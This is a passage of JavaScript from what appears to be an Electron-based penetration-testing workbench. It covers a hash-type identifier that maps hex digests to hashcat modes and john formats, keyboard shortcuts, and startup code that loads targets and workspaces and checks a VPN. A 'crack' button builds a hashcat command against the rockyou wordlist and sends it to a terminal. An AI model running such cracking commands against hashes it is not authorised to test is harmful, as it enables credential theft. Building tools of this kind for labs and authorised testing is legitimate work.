  { re: /^[a-f0-9]{56}$/i, name: 'SHA-224', m: 1300, john: 'raw-sha224' },
  { re: /^[a-f0-9]{40}$/i, name: 'SHA-1', m: 100, john: 'raw-sha1' },
  { re: /^[a-f0-9]{16}$/i, name: 'MySQL323', m: 200, john: 'mysql' },
]
// the 32-hex case is the big ambiguous one: MD5 vs NTLM vs more — list both
const HEX32 = [
  { name: 'MD5', m: 0, john: 'raw-md5' },
  { name: 'NTLM', m: 1000, john: 'nt' },
  { name: 'LM', m: 3000, john: 'lm' },
  { name: 'MD4', m: 900, john: 'raw-md4' },
]
function idHash(h) {
  h = h.trim()
  if (!h) return []
  if (/^[a-f0-9]{32}$/i.test(h)) return HEX32.slice()
  for (const r of HASH_RULES) if (r.re.test(h)) return [r]
  return []
}
function renderHashId() {
  const h = $('tb-hash-in').value
  const out = $('tb-hash-out')
  const hits = idHash(h)
  if (!h.trim()) { out.innerHTML = '<div class="empty">Paste a hash above.</div>'; return }
  if (!hits.length) { out.innerHTML = '<div class="empty">No match. Could be salted or an unusual format — try hashid / name-that-hash.</div>'; return }
  out.innerHTML = ''
  hits.forEach(hit => {
    const row = document.createElement('div')
    row.className = 'hash-hit'
    const mode = hit.m == null ? '—' : `-m ${hit.m}`
    row.innerHTML = `<span class="hash-name">${esc(hit.name)}</span>` +
      `<span class="hash-mode">hashcat ${esc(mode)}</span>` +
      `<span class="hash-john">john --format=${esc(hit.john)}</span>`
    if (hit.m != null) {
      const b = document.createElement('button')
      b.className = 'mini ghost'; b.textContent = 'crack'
      b.title = 'Send a hashcat command to the terminal'
      b.onclick = () => sendToTerm(`hashcat -m ${hit.m} '${h.trim().replace(/'/g, "")}' /usr/share/wordlists/rockyou.txt`)
      row.appendChild(b)
    }
    out.appendChild(row)
  })
}
$('tb-hash-in').addEventListener('input', renderHashId)

// ---------- KEYBOARD ----------
document.addEventListener('keydown', (e) => {
  // plain Ctrl+K is kill-line in the shell, so the shortcut needs Shift
  if (e.ctrlKey && e.shiftKey && e.key.toLowerCase() === 'k') {
    e.preventDefault(); filterInput.focus(); filterInput.select()
  } else if (e.ctrlKey && e.shiftKey && e.key.toLowerCase() === 't') {
    e.preventDefault(); createTerminal(true)
  } else if (e.ctrlKey && e.shiftKey && e.key.toLowerCase() === 'w') {
    e.preventDefault(); if (terms.size > 1) closeTerm(activeTermId)
  } else if (e.ctrlKey && e.shiftKey && e.key.toLowerCase() === 'm') {
    e.preventDefault(); mapOpen ? closeMap() : openMap()
  } else if (e.key === 'Escape') {
    if (mapOpen) { closeMap(); return }
    for (const m of document.querySelectorAll('.modal')) m.classList.add('hidden')
    setupDropdown.classList.add('hidden')
  }
})

// ---------- INIT ----------
;(async () => {
  const info = await api.invoke('app-info')
  shellName = info.shell || 'shell'
  $('sb-version').textContent = `v${info.version} · electron ${info.electron}`
  // fresh page: kill any shells orphaned by a reload, then open terminal tab 1
  api.send('term-reset')
  createTerminal(true)
  checkVpn()
  await loadTarget()
  await loadWorkspaces()
  if (target.workspace) {
    const res = await api.invoke('set-workspace', target.workspace)
    currentOutDir = res.outputDir
    await loadTarget()
  }
  await loadBox()
  updateDeleteBtn(); updateTermTitle(); clearOutputView()
  await checkEnv()
  startEnvPolling()
  await loadExamples()
  refreshOutput()
  term.focus()
})()
